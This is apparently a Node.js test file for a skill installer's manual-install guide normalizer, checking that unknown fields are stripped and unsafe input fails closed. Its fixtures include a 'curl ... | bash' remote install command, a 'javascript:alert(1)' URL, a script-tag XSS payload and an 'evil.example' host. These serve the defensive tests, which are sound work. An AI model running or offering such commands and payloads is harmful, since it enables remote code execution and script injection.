import assert from 'node:assert/strict';
import test from 'node:test';

import {
  manualReasonPresentation,
  normalizeManualInstallDetails,
} from '../scripts/static/manual-guide.mjs';

test('manual install details retain bounded useful data and discard unknown fields', () => {
  const details = normalizeManualInstallDetails({
    reason: 'file_too_large',
    source: 'owner/repo',
    skill: 'gstack',
    commit: 'a'.repeat(40),
    observed: { file: 'fixtures/large.bin', bytes: 28_825_632, secret: 'ignore' },
    limits: { fileBytes: 2_097_152, totalBytes: 20_971_520 },
    guide: {
      sourceUrl: `https://github.com/owner/repo/tree/${'a'.repeat(40)}`,
      readmeUrl: `https://github.com/owner/repo/blob/${'a'.repeat(40)}/README.md`,
      status: 'upstream_unverified',
      requirements: ['Git', 'Bun'],
      commands: [
        { command: './setup --host codex', risk: 'low', copyAllowed: true, unexpected: 'ignore' },
        { command: 'curl https://example.invalid/install.sh | bash', risk: 'high', copyAllowed: true },
      ],
      html: '<script>alert(1)</script>',
    },
    token: 'ignore',
  });

  assert.equal(details.reason, 'file_too_large');
  assert.deepEqual(details.observed, { file: 'fixtures/large.bin', bytes: 28_825_632 });
  assert.deepEqual(details.limits, { fileBytes: 2_097_152, totalBytes: 20_971_520 });
  assert.deepEqual(details.guide.requirements, ['Git', 'Bun']);
  assert.deepEqual(details.guide.commands[0], {
    command: './setup --host codex', risk: 'low', findings: [], copyAllowed: true,
  });
  assert.equal(details.guide.commands[1].risk, 'high');
  assert.equal(details.guide.commands[1].copyAllowed, false);
  assert.equal(Object.hasOwn(details, 'token'), false);
  assert.equal(Object.hasOwn(details.guide, 'html'), false);
});

test('manual guide normalization fails closed for unsafe URLs, risks and malformed payloads', () => {
  const details = normalizeManualInstallDetails({
    reason: 'unexpected',
    guide: {
      sourceUrl: 'javascript:alert(1)',
      readmeUrl: 'https://evil.example/README.md',
      requirements: [null, 'A'.repeat(400)],
      commands: [
        { command: 'echo safe', risk: 'unexpected', copyAllowed: true },
        null,
      ],
    },
  });

  assert.equal(details.reason, 'manual_install_required');
  assert.equal(details.guide.sourceUrl, '');
  assert.equal(details.guide.readmeUrl, '');
  assert.equal(details.guide.requirements[0].length, 240);
  assert.equal(details.guide.commands[0].risk, 'high');
  assert.equal(details.guide.commands[0].copyAllowed, false);
});

test('manual reasons expose stable bilingual presentation keys', () => {
  assert.deepEqual(manualReasonPresentation('file_too_large'), {
    reason: 'file_too_large',
    titleKey: 'manual.reason.file.title',
    copyKey: 'manual.reason.file.copy',
    tone: 'warning',
  });
  assert.equal(manualReasonPresentation('custom_setup_required').titleKey, 'manual.reason.setup.title');
  assert.equal(manualReasonPresentation('unknown').reason, 'manual_install_required');
});
